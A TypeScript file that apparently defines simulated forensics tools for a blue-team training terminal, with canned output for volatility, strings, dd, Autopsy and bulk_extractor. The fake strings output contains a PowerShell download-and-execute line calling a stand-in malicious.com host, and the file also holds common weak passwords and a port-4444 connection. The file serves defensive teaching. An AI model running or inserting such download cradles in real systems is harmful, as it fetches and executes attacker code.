import { Command } from '../types'

export const FORENSICS_COMMANDS: any[] = [
  {
    name: 'volatility',
    aliases: ['volatility', 'vol'],
    category: 'forensics',
    team: 'blue',
    help: 'Memory forensics framework',
    template: `Volatility 3 Framework 2.4.0
Profile: Win10x64_19041
INFO    : volatility3.framework.automagic.automagic   Automagically detecting profile
INFO    : volatility3.plugins.windows.pslist.PsList   Listing processes

Offset          Name                 PID  PPID  Threads  Handles  Session  Wow64  Start Time
0xffff9c812345  System                 4     0     120     1200     N/A     False  {timestamp}
0xffff9c812abc  Registry              96    4     20      500      N/A     False  {timestamp}
0xffff9c813def  smss.exe              412   4     2       30       N/A     False  {timestamp}
0xffff9c814abc  csrss.exe             512   512   10      500      0       False  {timestamp}
0xffff9c815def  winlogon.exe          612   512   4       200      1       False  {timestamp}
0xffff9c816abc  powershell.exe        1234  612   6       200      1       True   {timestamp}
0xffff9c817def  cmd.exe               2345  1234  3       100      1       True   {timestamp}
0xffff9c818def  malicious.exe         3456  1234  8       500      1       True   {timestamp}`,
    minArgs: 1,
    maxArgs: 2,
  },
  {
    name: 'strings',
    aliases: ['strings'],
    category: 'forensics',
    team: 'blue',
    help: 'Extract printable strings from binary',
    template: `strings /home/admin/suspicious.exe
!This program cannot be run in DOS mode
Rich
.text
.rdata
.data
.rsrc
IEX (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')
cmd.exe /c powershell -nop -w hidden -c IEX
http://malicious.com/payload.ps1
malicious.exe
powershell
DownloadString
IEX
WebClient
System.Net
$6$rounds=5000$salt$hash
password123
admin
root
toor
user123`,
    minArgs: 1,
    maxArgs: 2,
  },
  {
    name: 'dd',
    aliases: ['dd'],
    category: 'forensics',
    team: 'blue',
    help: 'Convert and copy files (disk imaging)',
    template: `dd if=/dev/sda of=/mnt/evidence/disk.img bs=4M status=progress
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.2 s, 27.3 MB/s
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.234 s, 27.3 MB/s
250000+0 records in
250000+0 records out
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.234 s, 27.3 MB/s
Disk image saved to /mnt/evidence/disk.img
SHA256: a1b2c3d4e5f6...`,
    minArgs: 2,
    maxArgs: 3,
  },
  {
    name: 'autopsy',
    aliases: ['autopsy'],
    category: 'forensics',
    team: 'blue',
    help: 'Digital forensics platform',
    template: `Autopsy 4.21.0
Case: CyberSec-Case-001
Data Source: /mnt/evidence/disk.img
Modules loaded:
  - File Analysis
  - Keyword Search
  - Timeline Analysis
  - Hash Lookup (NSRL, VirusTotal)
  - Email Analysis
  - Web Artifacts

Recent Activity:
  File: /home/admin/suspicious.exe
    Created: {timestamp}
    Modified: {timestamp}
    MD5: a1b2c3d4e5f6...
    SHA256: f1e2d3c4b5a6...
    VirusTotal: 45/72 detections
    YARA matches: suspicious_behavior

Timeline Events:
  {timestamp}  File created: /home/admin/suspicious.exe
  {timestamp}  Process execution: malicious.exe (PID 3456)
  {timestamp}  Network connection: 192.168.1.100:4444
  {timestamp}  Registry modification: HKLM\...\Run`,
    minArgs: 1,
    maxArgs: 2,
  },
  {
    name: 'bulk_extractor',
    aliases: ['bulk_extractor', 'bulk'],
    category: 'forensics',
    team: 'blue',
    help: 'Bulk email/URL/credit card extractor from disk images',
    template: `bulk_extractor 1.6.0
Input file: /mnt/evidence/disk.img
Output directory: /mnt/evidence/bulk_output
Threads: 4

Features extracted:
  email: 156 found
  url: 2,341 found
  credit_card: 0 found
  tcp: 1,234 found
  ip: 567 found
  domain: 89 found

Top domains:
  malicious.com: 45
  c2.server.net: 23
  exfil.domain.org: 12

Output written to /mnt/evidence/bulk_output/`,
    minArgs: 1,
    maxArgs: 2,
  },
]